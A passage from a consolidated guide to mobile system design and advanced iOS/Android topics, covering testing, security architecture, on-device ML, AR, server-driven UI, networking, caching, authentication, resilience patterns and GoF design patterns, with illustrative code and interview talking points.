    INT["Integration Tests (middle)\nXCTestCase with real DB\nRoom in-memory DB tests\nMedium cost"]
    UNIT["Unit Tests (base)\nXCTest (iOS)\nJUnit + Mockito (Android)\nFast, isolated, mocked deps"]

    UNIT --> INT --> E2E

    classDef e2e fill:#ef4444,color:#fff
    classDef int fill:#f59e0b,color:#fff
    classDef unit fill:#22c55e,color:#fff
    class E2E e2e
    class INT int
    class UNIT unit
```

| Tool | Platform | Type |
|---|---|---|
| XCTest | iOS | Unit + UI testing framework |
| Quick + Nimble | iOS | BDD-style specs |
| Espresso | Android | UI automation (in-process) |
| JUnit 4/5 + Mockito | Android | Unit tests |
| Detox | Cross-platform | E2E gray-box testing |

```kotlin
// Android Unit Test — ViewModel with coroutines
@OptIn(ExperimentalCoroutinesApi::class)
class UserViewModelTest {
    @get:Rule
    val coroutineRule = MainCoroutineRule()

    private val repository = mockk<UserRepository>()
    private lateinit var viewModel: UserViewModel

    @Before
    fun setup() {
        viewModel = UserViewModel(repository)
    }

    @Test
    fun `loads user successfully`() = runTest {
        val expected = User("1", "Alice", "alice@example.com")
        coEvery { repository.findById("1") } returns expected

        viewModel.loadUser("1")

        assertEquals(UiState.Success(expected), viewModel.uiState.value)
    }
}
```

---

## 13. Privacy & Security

### Security Architecture

```mermaid
flowchart TD
    subgraph Auth["Authentication"]
        BIO["Biometric\nFace ID / Touch ID\nFingerprint"]
        MFA["MFA\nOTP + biometric"]
        OAUTH["OAuth 2.0\nSocial login, SSO"]
    end

    subgraph Storage["Secure Storage"]
        KC["Keychain (iOS)\nHardware-backed encryption"]
        KS["KeyStore (Android)\nTEE / Strongbox"]
    end

    subgraph Network["Network Security"]
        PIN["Certificate Pinning\nPrevents MITM"]
        TLS["TLS 1.3\nHTTPS only"]
    end

    subgraph Data["Data Protection"]
        ENC["AES-256 Encryption\nSensitive data at rest"]
        ANON["Data Anonymization\nRemove PII before analytics"]
    end

    classDef auth fill:#22c55e,color:#fff
    classDef storage fill:#8b5cf6,color:#fff
    classDef network fill:#1e40af,color:#fff
    classDef data fill:#f59e0b,color:#fff
    class BIO,MFA,OAUTH auth
    class KC,KS storage
    class PIN,TLS network
    class ENC,ANON data
```

### Interview Talking Points

| Question | Answer |
|---|---|
| Where should you store auth tokens on iOS? | Keychain — hardware-backed, encrypted, survives app reinstall. Never `UserDefaults` (unencrypted, accessible in backups). |
| Where should you store auth tokens on Android? | `EncryptedSharedPreferences` (uses Android Keystore under the hood) or directly in Keystore with a symmetric key. |
| What is App Transport Security (ATS)? | iOS policy requiring HTTPS for all network connections (unless explicitly exempted). Enforced since iOS 9. |
| What is biometric authentication flow? | Use `LocalAuthentication` (iOS) / `BiometricPrompt` (Android) to authenticate. On success, retrieve the key from Keychain/Keystore to decrypt data or authenticate API calls. |
| What is jailbreak/root detection? | Checking if device is jailbroken (iOS) or rooted (Android). Jailbreaking bypasses OS security — sensitive apps (banking) refuse to run on compromised devices. |

---

## 14. Advanced Topics

### On-Device ML

| Platform | Framework | Use Case |
|---|---|---|
| iOS | CoreML | Object detection, NLP, image classification |
| iOS | Create ML | Training custom models on device |
| Android | ML Kit (Firebase) | Text recognition, face detection, barcode scanning |
| Cross-platform | TFLite (TensorFlow Lite) | Small models optimized for mobile inference |

### AR & VR

| Platform | SDK | Features |
|---|---|---|
| iOS | ARKit | Plane detection, face tracking, LiDAR depth |
| Android | ARCore | Motion tracking, environmental understanding |
| Cross-platform | Unity AR Foundation | Single codebase for iOS + Android AR |
| Vision Pro | RealityKit | Spatial computing, mixed reality |

### Server-Driven UI (SDUI)

```mermaid
flowchart LR
    SERVER["Backend\nReturns UI description as JSON\n{type: 'Button', label: 'Buy', action: 'checkout'}"]
    -->|"JSON payload"| CLIENT["Client Renderer\nInterprets JSON → native components"]
    CLIENT --> NATIVE["Renders native\nUIButton / Compose Button"]

    classDef server fill:#8b5cf6,color:#fff
    classDef client fill:#22c55e,color:#fff
    class SERVER server
    class CLIENT,NATIVE client
```

SDUI benefits: update UI without app release, A/B test layouts server-side, single source of truth for all clients.

### Cross-Platform Frameworks

| Framework | Language | Approach | Performance |
|---|---|---|---|
| React Native | JavaScript/TypeScript | JS bridge → native components | Good (JSI in new arch) |
| Flutter | Dart | Custom rendering engine (Skia/Impeller) | Excellent |
| Xamarin | C# | Compiled to native | Good |
| KMM (Kotlin Multiplatform) | Kotlin | Shared business logic, native UI | Excellent (native UI) |

---

## 15. Interview Strategy

### Mobile System Design Interview Framework

```mermaid
flowchart TD
    CLARIFY["1. Clarify Requirements\n5 minutes\nFunctional scope\nNon-functional (offline? real-time?)"]
    NFR["2. Non-Functional Requirements\nPerformance, Security, Battery\nData volume, User scale"]
    ARCH["3. High-Level Architecture\nChoose pattern (MVVM/MVI)\nIdentify key components"]
    DATA["4. Data Model\nEntities, storage choice\nOffline sync strategy"]
    API["5. API & Interfaces\nEndpoints, protocols\nPagination strategy"]
    DEEP["6. Deep Dive\nOne area in depth\nAlgorithm, caching, real-time"]
    TRADE["7. Trade-offs\nAcknowledge alternatives\nExplain your choices"]

    CLARIFY --> NFR --> ARCH --> DATA --> API --> DEEP --> TRADE

    classDef step fill:#8b5cf6,color:#fff
    class CLARIFY,NFR,ARCH,DATA,API,DEEP,TRADE step
```

### Common Trade-off Questions

| Trade-off | When to choose A | When to choose B |
|---|---|---|
| REST vs GraphQL | Simple stable APIs, RESTful semantics | Multiple clients with different data needs |
| Native vs Cross-platform | Max performance, deep platform features | Code sharing, limited iOS/Android teams |
| WebSocket vs SSE | Bidirectional (chat, gaming) | Server-only push (notifications, feeds) |
| Limit-Offset vs Cursor | Simple admin dashboards | High-scale feeds, infinite scroll |
| CoreData vs Realm | App-only data, CloudKit sync | Complex queries, faster migrations |

### Architecture Decision Template

When asked "How would you design X?":
1. **Clarify** — "Is offline support needed? Expected user scale?"
2. **State the pattern** — "I'd use MVVM because ViewModels survive rotation and are easily testable"
3. **Identify layers** — Presentation → Domain → Data
4. **Data flow** — "User action → ViewModel → Repository → API/DB → StateFlow → UI recompose"
5. **Trade-offs** — "MVVM is more boilerplate than MVC but the testability benefit justifies it at this scale"

### Red Flags to Avoid in Interviews

| Red Flag | Better Answer |
|---|---|
| "I'd put everything in the ViewController" | Describe MVVM/VIPER — logic belongs in ViewModel/Interactor |
| "I'd use global singletons for state" | Use scoped DI containers, ViewModel scoping |
| "I'd reload everything on app resume" | Implement smart refresh — check timestamp, only fetch if stale |
| "Pagination isn't needed, just load all data" | Always design for pagination — mobile bandwidth and memory are limited |
| "I'd store tokens in UserDefaults" | Keychain (iOS) / EncryptedSharedPreferences (Android) |

---

*Mobile System Design — Complete Guide | Generated July 2026*


---

<a id="document-006"></a>
## Source: `consolidated_md\Description-UI-Framework-Topics-Complete.md`

> Source content follows verbatim. The archived source is the canonical copy.

# Mobile Advanced Topics — Complete Guide (iOS & Android)

---

## Table of Contents

1. [Advanced Mobile Features](#1-advanced-mobile-features)
   - [On-Device Machine Learning](#11-on-device-machine-learning)
   - [Augmented Reality (AR)](#12-augmented-reality-ar)
   - [Wearables](#13-wearables)
   - [Foldable Devices & Multi-Window](#14-foldable-devices--multi-window)
   - [Server-Driven UI (SDUI)](#15-server-driven-ui-sdui)
   - [Cross-Platform Development](#16-cross-platform-development)
   - [Internationalization & Localization (i18n / l10n)](#17-internationalization--localization-i18n--l10n)
2. [API Design & Networking — Deep Dive](#2-api-design--networking--deep-dive)
   - [Protocol Comparison](#21-protocol-comparison)
   - [Pagination Strategies](#22-pagination-strategies)
   - [HTTP Clients](#23-http-clients)
   - [Serialization](#24-serialization)
   - [Offline Sync & Delta Updates](#25-offline-sync--delta-updates)
   - [Caching Strategies](#26-caching-strategies)
   - [Authentication Flows](#27-authentication-flows)
   - [Retry Policies & Resilience](#28-retry-policies--resilience)
3. [GOF Design Patterns — Full Reference](#3-gof-design-patterns--full-reference)
4. [Interview Strategy — Deep Dive](#4-interview-strategy--deep-dive)

---

## 1. Advanced Mobile Features

### 1.1 On-Device Machine Learning

#### Architecture

```mermaid
flowchart TD
    subgraph iOS_ML["iOS — CoreML"]
        CM_IN["Image / Text / Sensor Data\nInput"] -->
        CM_PROC["CoreML Model\n(.mlmodel file)"] -->
        CM_OUT["Classification / Detection\nOutput"]
        CREATE["Create ML\nTrain on Mac, deploy to device"]
    end

    subgraph Android_ML["Android — TFLite / ML Kit"]
        TF_IN["Input Data"] -->
        TF_PROC["TFLite Interpreter\n(.tflite model)"] -->
        TF_OUT["Inference Output"]
        MLKIT["ML Kit (Firebase)\nPre-built models:\nFace, Barcode, OCR"]
    end

    subgraph Benefits["On-Device Advantages"]
        PRIV["Privacy — data never leaves device"]
        PERF["Performance — no network latency"]
        OFFLINE2["Offline — works without connectivity"]
    end

    classDef ios fill:#0078D4,color:#fff
    classDef android fill:#22c55e,color:#fff
    classDef benefit fill:#22c55e,color:#fff
    class CM_IN,CM_PROC,CM_OUT,CREATE ios
    class TF_IN,TF_PROC,TF_OUT,MLKIT android
    class PRIV,PERF,OFFLINE2 benefit
```

#### CoreML Implementation (iOS)

```swift
import CoreML
import Vision

class ImageClassifier {
    private let model: VNCoreMLModel

    init() throws {
        let coreMLModel = try MobileNetV2(configuration: MLModelConfiguration()).model
        model = try VNCoreMLModel(for: coreMLModel)
    }

    func classify(image: UIImage) async throws -> [Classification] {
        guard let cgImage = image.cgImage else { throw ClassifierError.invalidImage }

        return try await withCheckedThrowingContinuation { continuation in
            let request = VNCoreMLRequest(model: model) { request, error in
                if let error { return continuation.resume(throwing: error) }
                let results = request.results as? [VNClassificationObservation] ?? []
                let classifications = results.prefix(5).map {
                    Classification(label: $0.identifier, confidence: $0.confidence)
                }
                continuation.resume(returning: classifications)
            }

            let handler = VNImageRequestHandler(cgImage: cgImage)
            try? handler.perform([request])
        }
    }
}
```

#### TFLite Implementation (Android)

```kotlin
import org.tensorflow.lite.Interpreter
import java.nio.ByteBuffer

class ImageClassifier(context: Context) {
    private val interpreter: Interpreter

    init {
        val modelFile = loadModelFile(context, "mobilenet_v2.tflite")
        interpreter = Interpreter(modelFile)
    }

    fun classify(bitmap: Bitmap): List<Pair<String, Float>> {
        val inputBuffer = preprocessBitmap(bitmap) // resize to 224x224, normalize
        val outputBuffer = Array(1) { FloatArray(1000) } // ImageNet classes

        interpreter.run(inputBuffer, outputBuffer)

        return outputBuffer[0]
            .mapIndexed { index, confidence -> LABELS[index] to confidence }
            .sortedByDescending { it.second }
            .take(5)
    }
}
```

### Interview Talking Points

| Question | Answer |
|---|---|
| What is CoreML and when would you use it? | Apple's ML inference framework for running pre-trained models on-device. Use it when you need low-latency inference, privacy (data stays local), or offline capability. |
| What is the difference between ML Kit and TFLite? | ML Kit (Firebase): pre-built high-level APIs for common tasks (face detection, OCR). TFLite: lower-level runtime for custom models — more flexibility, more integration work. |
| What are Neural Engine vs CPU inference? | Neural Engine (iOS A-series, Android NPU): dedicated hardware for ML, 10-20x faster and more power-efficient than CPU inference. CoreML automatically routes to Neural Engine when possible. |

---

### 1.2 Augmented Reality (AR)

#### AR Architecture

```mermaid
flowchart TD
    subgraph ARKit["iOS ARKit"]
        CAMERA_IOS["Camera + LiDAR\nCapture feed"] -->
        TRACKING_IOS["World Tracking\nPlane detection, anchors"] -->
        RENDER_IOS["RealityKit / SceneKit\nRender 3D content on top"]
    end

    subgraph ARCore["Android ARCore"]
        CAMERA_AND["Camera + Depth\nCapture feed"] -->
        TRACKING_AND["Motion Tracking\nEnvironmental understanding"] -->
        RENDER_AND["OpenGL / ARCore SDK\nRender content"]
    end

    subgraph Unity["Cross-Platform AR Foundation"]
        AF["AR Foundation\nUnity plugin"] --> IOS_EXP["iOS export\nARKit under the hood"]
        AF --> AND_EXP["Android export\nARCore under the hood"]
    end

    classDef ios fill:#0078D4,color:#fff
    classDef android fill:#22c55e,color:#fff
    classDef cross fill:#8b5cf6,color:#fff
    class CAMERA_IOS,TRACKING_IOS,RENDER_IOS ios
    class CAMERA_AND,TRACKING_AND,RENDER_AND android
    class AF,IOS_EXP,AND_EXP cross
```

| Feature | ARKit (iOS) | ARCore (Android) |
|---|---|---|
| Plane Detection | Horizontal + Vertical | Horizontal + Vertical |
| LiDAR Integration | Yes (Pro devices) | No (depth varies by device) |
| Face Tracking | Face ID devices | Some devices |
| Image Tracking | Yes | Yes |
| Object Detection | Yes | Yes (partial) |

---

### 1.3 Wearables

| Platform | Framework | Capabilities |
|---|---|---|
| Apple Watch | WatchKit + SwiftUI | Complications, notifications, HealthKit, Core Motion |
| watchOS | ClockKit | Custom watch faces, timeline complications |
| Wear OS | Compose for Wear OS | Material You tiles, Ambient mode, Health Services |

```swift
// Apple Watch Complication (WatchKit)
class ComplicationController: NSObject, CLKComplicationDataSource {
    func getCurrentTimelineEntry(
        for complication: CLKComplication,
        withHandler handler: @escaping (CLKComplicationTimelineEntry?) -> Void
    ) {
        let template = CLKComplicationTemplateGraphicCircularView(
            GraphicCircularView(stepCount: 8432, goal: 10000)
        )
        handler(CLKComplicationTimelineEntry(date: Date(), complicationTemplate: template))
    }
}
```

---

### 1.4 Foldable Devices & Multi-Window

```kotlin
// Android — WindowManager for foldable hinge position
class MainActivity : AppCompatActivity() {
    private lateinit var windowInfoTracker: WindowInfoTracker

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        windowInfoTracker = WindowInfoTracker.getOrCreate(this)
    }

    override fun onStart() {
        super.onStart()
        lifecycleScope.launch {
            windowInfoTracker.windowLayoutInfo(this@MainActivity).collect { info ->
                info.displayFeatures.filterIsInstance<FoldingFeature>().firstOrNull()?.let { fold ->
                    when {
                        fold.state == FoldingFeature.State.HALF_OPENED -> adaptToTableTopMode()
                        fold.orientation == FoldingFeature.Orientation.VERTICAL -> adaptToBookMode()
                        else -> useFullScreenLayout()
                    }
                }
            }
        }
    }
}
```

Best practices for foldables:
- Never hardcode screen dimensions
- Use `WindowSizeClass` (Compact / Medium / Expanded) to adapt layouts
- Test on both folded and unfolded states
- Support multi-window / split-screen without breaking state

---

### 1.5 Server-Driven UI (SDUI)

#### SDUI Architecture

```mermaid
flowchart TD
    CMS["CMS / Backend\nBuilds UI descriptor as JSON"] -->|"REST / GraphQL"| CLIENT["Mobile Client\nJSON Renderer"]

    subgraph JSON_Schema["UI Schema (JSON)"]
        JS["{
  type: 'Screen',
  components: [
    {type: 'Header', title: 'Flash Sale'},
    {type: 'ProductGrid', data: '/api/flash-sale'},
    {type: 'Button', label: 'View All', action: {type: 'navigate', route: '/all'}}
  ]
}"]
    end

    CLIENT -->|"Parses schema"| RENDERER["Component Registry\nmap type → native component"]
    RENDERER --> NATIVE["Renders\nNative UI components"]

    classDef server fill:#8b5cf6,color:#fff
    classDef client fill:#22c55e,color:#fff
    class CMS,JS server
    class CLIENT,RENDERER,NATIVE client
```

```typescript
// SDUI Component Registry (React Native)
type ComponentType = 'Header' | 'ProductGrid' | 'Button' | 'Banner';

const componentRegistry: Record<ComponentType, React.ComponentType<any>> = {
  Header: HeaderComponent,
  ProductGrid: ProductGridComponent,
  Button: ButtonComponent,
  Banner: BannerComponent,
};

function SDUIRenderer({ schema }: { schema: ScreenSchema }) {
  return (
    <View>
      {schema.components.map((component, idx) => {
        const Component = componentRegistry[component.type as ComponentType];
        if (!Component) return null;
        return <Component key={idx} {...component} />;
      })}
    </View>
  );
}
```

#### SDUI Trade-offs

| Advantage | Disadvantage |
|---|---|
| UI changes without App Store release | Increases client complexity (schema versioning) |
| Server-side A/B testing of layouts | Harder to debug — need schema inspector tools |
| Personalized UIs per user segment | Accessibility and deep-linking require careful design |
| Single source of truth across platforms | Initial load: UI depends on API call (latency) |

---

### 1.6 Cross-Platform Development

#### Framework Architecture Comparison

```mermaid
flowchart TD
    subgraph RN["React Native"]
        JS_RN["JavaScript / TypeScript\nBusiness Logic"] -->|"JSI Bridge\n(new arch)"| NATIVE_RN["Native Components\nUIKit / Android Views"]
    end

    subgraph Flutter["Flutter"]
        DART["Dart\nBusiness Logic + UI"] -->|"Skia / Impeller\nCustom renderer"| CANVAS["Platform Canvas\nNo native components"]
    end

    subgraph KMM["Kotlin Multiplatform"]
        SHARED["Kotlin\nShared Business Logic\nRepositories, ViewModels"] -->|"compiled"| IOS_K["iOS Swift UI\nNative UI"]
        SHARED -->|"compiled"| AND_K["Android Jetpack Compose\nNative UI"]
    end

    classDef rn fill:#ef4444,color:#fff
    classDef flutter fill:#1e40af,color:#fff
    classDef kmm fill:#8b5cf6,color:#fff
    class JS_RN,NATIVE_RN rn
    class DART,CANVAS flutter
    class SHARED,IOS_K,AND_K kmm
```

| Framework | Language | UI Approach | Performance | Code Sharing |
|---|---|---|---|---|
| React Native | TypeScript | Native components | Good (JSI) | ~70% |
| Flutter | Dart | Custom renderer | Excellent | ~90% |
| Kotlin Multiplatform | Kotlin | Native UI per platform | Excellent | ~50% (logic only) |
| Xamarin | C# | Xamarin.Forms or native | Good | ~60% |

### When to Choose Each

| Situation | Recommendation |
|---|---|
| Existing React web team | React Native — leverage TypeScript skills |
| Need pixel-perfect custom UI | Flutter — independent renderer |
| iOS/Android native teams want shared logic | Kotlin Multiplatform |
| Enterprise + Microsoft stack | Xamarin / MAUI |
| Full native performance, no compromise | Separate native apps |

---

### 1.7 Internationalization & Localization (i18n / l10n)

```mermaid
flowchart LR
    I18N["i18n\nInternationalization\nCode supports multiple languages\n(no hardcoded strings)"] -->
    L10N["l10n\nLocalization\nTranslations + region-specific\ndate, currency, text direction formats"]

    classDef i18n fill:#8b5cf6,color:#fff
    classDef l10n fill:#22c55e,color:#fff
    class I18N i18n
    class L10N l10n
```

```swift
// iOS — NSLocalizedString
let greeting = NSLocalizedString("greeting.hello", comment: "Main greeting")
// Localizable.strings (en): "greeting.hello" = "Hello";
// Localizable.strings (fr): "greeting.hello" = "Bonjour";

// Date formatting — always use locale-aware formatters
let formatter = DateFormatter()
formatter.dateStyle = .long
formatter.locale = Locale.current // adapts to user's locale
let localizedDate = formatter.string(from: Date())
```

```kotlin
// Android — strings.xml
// res/values/strings.xml (default English)
// res/values-fr/strings.xml (French)
// <string name="greeting_hello">Hello</string>

val greeting = getString(R.string.greeting_hello) // auto-selects locale

// RTL layout support
android:layoutDirection="locale" // honor system RTL preference

// NumberFormat for locale-aware currency
val formatter = NumberFormat.getCurrencyInstance(Locale.getDefault())
val price = formatter.format(9.99) // "$9.99" or "9,99 €" based on locale
```

| i18n Consideration | Details |
|---|---|
| String externalization | Never hardcode user-visible strings — use resource files |
| Date/Time formatting | Use system locale formatters — never hardcode "MM/DD/YYYY" |
| RTL layouts | Arabic, Hebrew — test with RTL pseudo-locale |
| Currency / Number | Use `NumberFormat` / `Locale` — 1,000 vs 1.000 varies by country |
| Plural forms | English: 1 item / 2 items. Russian: 1/2/5 items all have different forms |

---

## 2. API Design & Networking — Deep Dive

### 2.1 Protocol Comparison

```mermaid
flowchart LR
    subgraph Protocols["API Protocols"]
        REST["REST\nHTTP + JSON\nStateless, resource-based"]
        GRAPHQL["GraphQL\nQuery language\nClient-specified fields\nSingle endpoint"]
        GRPC["gRPC\nHTTP/2 + Protobuf\nBidirectional streaming\nStrong types"]
        WS2["WebSocket\nPersistent TCP\nBidirectional real-time"]
    end

    classDef prot fill:#8b5cf6,color:#fff
    class REST,GRAPHQL,GRPC,WS2 prot
```

| Protocol | Format | Ideal Use |
|---|---|---|
| REST | JSON over HTTP | Standard CRUD, public APIs, simplicity |
| GraphQL | JSON query language | Complex data requirements, multiple clients |
| gRPC | Protobuf over HTTP/2 | Microservices, high-throughput, mobile streaming |
| WebSocket | Binary/text frames | Chat, gaming, live collaboration |
| SSE | Text/event-stream | Server-to-client push (notifications, feeds) |

---

### 2.2 Pagination Strategies

```mermaid
flowchart TD
    Q1{"Data changes\nfrequently?"} -->|"Yes"| CURSOR["Cursor-Based\nOpaque token\nStable across inserts/deletes"]
    Q1 -->|"No"| Q2{"Need jump\nto page?"} -->|"Yes"| OFFSET["Limit-Offset\nPage 5 = OFFSET 80\nSimple but drifts"]
    Q2 -->|"No"| KEYSET["Keyset Pagination\nWHERE id > lastId\nFast index scan"]

    classDef decision fill:#8b5cf6,color:#fff
    classDef solution fill:#22c55e,color:#fff
    class Q1,Q2 decision
    class CURSOR,OFFSET,KEYSET solution
```

```typescript
// Cursor-based pagination — TanStack Query
interface PaginatedResponse<T> {
  data: T[];
  nextCursor: string | null;
}

function useInfiniteUsers() {
  return useInfiniteQuery({
    queryKey: ['users'],
    queryFn: ({ pageParam }) =>
      fetch(`/api/users?cursor=${pageParam}&limit=20`).then(r => r.json()),
    getNextPageParam: (lastPage: PaginatedResponse<User>) => lastPage.nextCursor,
    initialPageParam: undefined,
  });
}

// Render with IntersectionObserver trigger
function UserList() {
  const { data, fetchNextPage, hasNextPage } = useInfiniteUsers();
  const sentinel = React.useRef<HTMLDivElement>(null);

  React.useEffect(() => {
    const observer = new IntersectionObserver(entries => {
      if (entries[0].isIntersecting && hasNextPage) fetchNextPage();
    });
    if (sentinel.current) observer.observe(sentinel.current);
    return () => observer.disconnect();
  }, [hasNextPage, fetchNextPage]);

  return (
    <>
      {data?.pages.flatMap(p => p.data).map(user => <UserCard key={user.id} user={user} />)}
      <div ref={sentinel} />
    </>
  );
}
```

---

### 2.3 HTTP Clients

| Client | Platform | Key Features |
|---|---|---|
| `URLSession` | iOS native | Async/await, background downloads, certificate pinning |
| Alamofire | iOS third-party | Chainable API, interceptors, multipart uploads |
| `OkHttp` | Android native | Interceptors, connection pooling, caching |
| Retrofit | Android third-party | Type-safe interface, Coroutines, Gson/Moshi |

```swift
// URLSession — modern async/await
struct NetworkClient {
    func fetch<T: Decodable>(_ url: URL) async throws -> T {
        var request = URLRequest(url: url)
        request.setValue("Bearer \(TokenManager.shared.token)", forHTTPHeaderField: "Authorization")

        let (data, response) = try await URLSession.shared.data(for: request)

        guard let httpResponse = response as? HTTPURLResponse,
              (200..<300).contains(httpResponse.statusCode) else {
            throw NetworkError.badStatusCode
        }

        return try JSONDecoder().decode(T.self, from: data)
    }
}
```

---

### 2.4 Serialization

| Library | Platform | Format | Speed |
|---|---|---|---|
| `Codable` | iOS (Swift) | JSON / other | Fast |
| `Moshi` | Android (Kotlin) | JSON | Fast, null-safe |
| `Gson` | Android (Java/Kotlin) | JSON | Moderate |
| `Kotlinx.serialization` | KMM | JSON / Protobuf | Fast, multiplatform |
| Protocol Buffers | Cross-platform | Binary | Very fast, compact |

```kotlin
// Moshi (Android) — type-safe JSON
@JsonClass(generateAdapter = true)
data class User(
    @Json(name = "user_id") val id: String,
    val name: String,
    val email: String,
    val createdAt: Instant? = null
)

val moshi = Moshi.Builder()
    .add(KotlinJsonAdapterFactory())
    .add(Date::class.java, Rfc3339DateJsonAdapter())
    .build()

val adapter = moshi.adapter(User::class.java)
val user = adapter.fromJson(jsonString) // parse
val json = adapter.toJson(user) // serialize
```

---

### 2.5 Offline Sync & Delta Updates

```mermaid
flowchart TD
    APP["Mobile App"] -->|"Request + lastSyncedAt"| SERVER["Server"]
    SERVER -->|"Only changed records since lastSyncedAt"| APP

    subgraph Delta["Delta Update Flow"]
        FULL["Full sync\nFirst load — all data"]
        DELTA["Delta sync\nOnly changes since last sync\nETag / timestamp / version vectors"]
    end

    subgraph Conflict["Conflict Resolution"]
        LW["Last Write Wins"]
        MERGE["3-way merge"]
        CRDT["CRDT\nConflict-free replicated data types"]
    end

    classDef flow fill:#8b5cf6,color:#fff
    class FULL,DELTA,LW,MERGE,CRDT flow
```

```typescript
// Delta sync with ETags
async function syncData(localVersion: string | null) {
  const headers: Record<string, string> = {};
  if (localVersion) {
    headers['If-None-Match'] = localVersion; // send cached ETag
  }

  const response = await fetch('/api/sync', { headers });

  if (response.status === 304) {
    return { changed: false }; // data unchanged — use local cache
  }

  const newEtag = response.headers.get('ETag');
  const data = await response.json();

  await localDB.applyDelta(data.changes); // apply only deltas
  await storage.set('syncEtag', newEtag);

  return { changed: true, data };
}
```

---

### 2.6 Caching Strategies

| Strategy | Behavior | Use For |
|---|---|---|
| Cache-First | Return cache immediately; update in background | Read-heavy content, images |
| Network-First | Try network; fall back to cache on failure | Fresh data critical, API responses |
| Stale-While-Revalidate | Return cache immediately; fetch new version in background | News feeds, profile data |
| Cache-Only | Only serve from cache; never network | Precached static assets |

```swift
// iOS — URLCache with custom caching policy
let cache = URLCache(memoryCapacity: 10_000_000, diskCapacity: 50_000_000)
URLCache.shared = cache

var request = URLRequest(url: url)
request.cachePolicy = .returnCacheDataElseLoad // cache-first
// .reloadIgnoringLocalCacheData — network-first
// .useProtocolCachePolicy — honor Cache-Control headers
```

---

### 2.7 Authentication Flows

```mermaid
sequenceDiagram
    participant App
    participant AuthServer
    participant ResourceServer

    App->>AuthServer: POST /token\n(client_id, code, redirect_uri)
    AuthServer-->>App: {access_token, refresh_token, expires_in}
    App->>ResourceServer: GET /api/data\nAuthorization: Bearer {access_token}
    ResourceServer-->>App: 200 data

    Note over App: access_token expires
    App->>AuthServer: POST /token\n(grant_type=refresh_token, refresh_token)
    AuthServer-->>App: {new_access_token, new_refresh_token}
```

| Auth Method | Use Case | Security |
|---|---|---|
| OAuth 2.0 + PKCE | Social login, third-party auth | High — no client secret on device |
| Biometric | Local app authentication | Very high — hardware-backed |
| JWT + Refresh Token | API authentication | Medium-High — token expiry critical |
| API Key | Server-to-server, private apps | Medium — must be stored securely |
| MFA (OTP + biometric) | Banking, high-security apps | Very high |

```swift
// Biometric authentication (iOS — LocalAuthentication)
import LocalAuthentication

func authenticateWithBiometrics() async -> Bool {
    let context = LAContext()
    var error: NSError?

    guard context.canEvaluatePolicy(.deviceOwnerAuthenticationWithBiometrics, error: &error) else {
        return false
    }

    do {
        let success = try await context.evaluatePolicy(
            .deviceOwnerAuthenticationWithBiometrics,
            localizedReason: "Authenticate to access your account"
        )
        return success
    } catch {
        return false
    }
}
```

---

### 2.8 Retry Policies & Resilience

```typescript
// Exponential backoff with jitter
async function fetchWithRetry<T>(
  url: string,
  options?: RequestInit,
  maxRetries = 3
): Promise<T> {
  let lastError: Error | null = null;

  for (let attempt = 0; attempt <= maxRetries; attempt++) {
    try {
      const response = await fetch(url, options);
      if (!response.ok) throw new Error(`HTTP ${response.status}`);
      return await response.json();
    } catch (error) {
      lastError = error as Error;
      if (attempt < maxRetries) {
        const baseDelay = Math.pow(2, attempt) * 1000; // 1s, 2s, 4s
        const jitter = Math.random() * 1000; // 0-1s random jitter
        await new Promise(resolve => setTimeout(resolve, baseDelay + jitter));
      }
    }
  }

  throw lastError!;
}

// Circuit Breaker pattern
class CircuitBreaker {
  private failureCount = 0;
  private lastFailureTime = 0;
  private state: 'CLOSED' | 'OPEN' | 'HALF_OPEN' = 'CLOSED';

  async execute<T>(fn: () => Promise<T>): Promise<T> {
    if (this.state === 'OPEN') {
      if (Date.now() - this.lastFailureTime < 30_000) {
        throw new Error('Circuit open — fast fail');
      }
      this.state = 'HALF_OPEN';
    }

    try {
      const result = await fn();
      this.onSuccess();
      return result;
    } catch (error) {
      this.onFailure();
      throw error;
    }
  }

  private onSuccess() { this.failureCount = 0; this.state = 'CLOSED'; }
  private onFailure() {
    this.failureCount++;
    this.lastFailureTime = Date.now();
    if (this.failureCount >= 5) this.state = 'OPEN';
  }
}
```

---

## 3. GOF Design Patterns — Full Reference

### Creational Patterns (5)

```mermaid
flowchart TD
    subgraph Creational["Creational — Object Creation"]
        SINGLETON["Singleton\nOne instance\nNetworkManager.shared"]
        FACTORY["Factory Method\nSubclass creates object\nViewControllerFactory.make()"]
        ABSTRACT["Abstract Factory\nFamily of objects\nThemeFactory → Light/Dark"]
        BUILDER["Builder\nStep-by-step construction\nURLRequest.Builder()"]
        PROTOTYPE["Prototype\nClone existing object\nCopy configuration with override"]
    end

    classDef pattern fill:#8b5cf6,color:#fff
    class SINGLETON,FACTORY,ABSTRACT,BUILDER,PROTOTYPE pattern
```

| Pattern | Intent | Mobile Example |
|---|---|---|
| Singleton | Single globally accessible instance | `URLSession.shared`, `UserDefaults.standard`, `Database.shared` |
| Factory Method | Subclass decides object creation | `UIViewController` factory, `ViewModelFactory.make(type:)` |
| Abstract Factory | Creates families of related objects | `UIComponentFactory` → LightTheme / DarkTheme versions of buttons/colors |
| Builder | Multi-step object construction, method chaining | `AlertController.Builder()`, `URLComponents`, `OkHttpClient.Builder()` |
| Prototype | Clone an existing object as a base | `NSCopying`, copying a pre-configured request template with overrides |

### Structural Patterns (7)

```mermaid
flowchart TD
    subgraph Structural["Structural — Object Composition"]
        ADAPTER["Adapter\nBridge incompatible interfaces"]
        BRIDGE["Bridge\nAbstraction from implementation"]
        COMPOSITE["Composite\nTree of objects\nUIView hierarchy"]
        DECORATOR["Decorator\nWraps with extra behavior\nLogging wrapper"]
        FACADE["Facade\nSimplified interface\nAuthManager"]
        FLYWEIGHT["Flyweight\nShare common state\nReusable table cells"]
        PROXY["Proxy\nSurrogate / placeholder\nLazy image loading"]
    end

    classDef pattern fill:#1e40af,color:#fff
    class ADAPTER,BRIDGE,COMPOSITE,DECORATOR,FACADE,FLYWEIGHT,PROXY pattern
```

| Pattern | Intent | Mobile Example |
|---|---|---|
| Adapter | Convert incompatible interface to expected one | Wrapping a 3rd-party SDK to conform to your `AnalyticsProtocol` interface |
| Bridge | Separate abstraction from implementation | `MediaPlayer` abstraction bridging AVFoundation (iOS) vs ExoPlayer (Android) |
| Composite | Treat tree of objects uniformly | `UIView` hierarchy — both leaf views and container views respond to same hit-testing |
| Decorator | Add behavior by wrapping without subclassing | Caching decorator around `URLSession`, logging decorator around Repository |
| Facade | Simplified interface to complex subsystem | `AuthManager` hiding Keychain + token refresh + biometric + OAuth under one API |
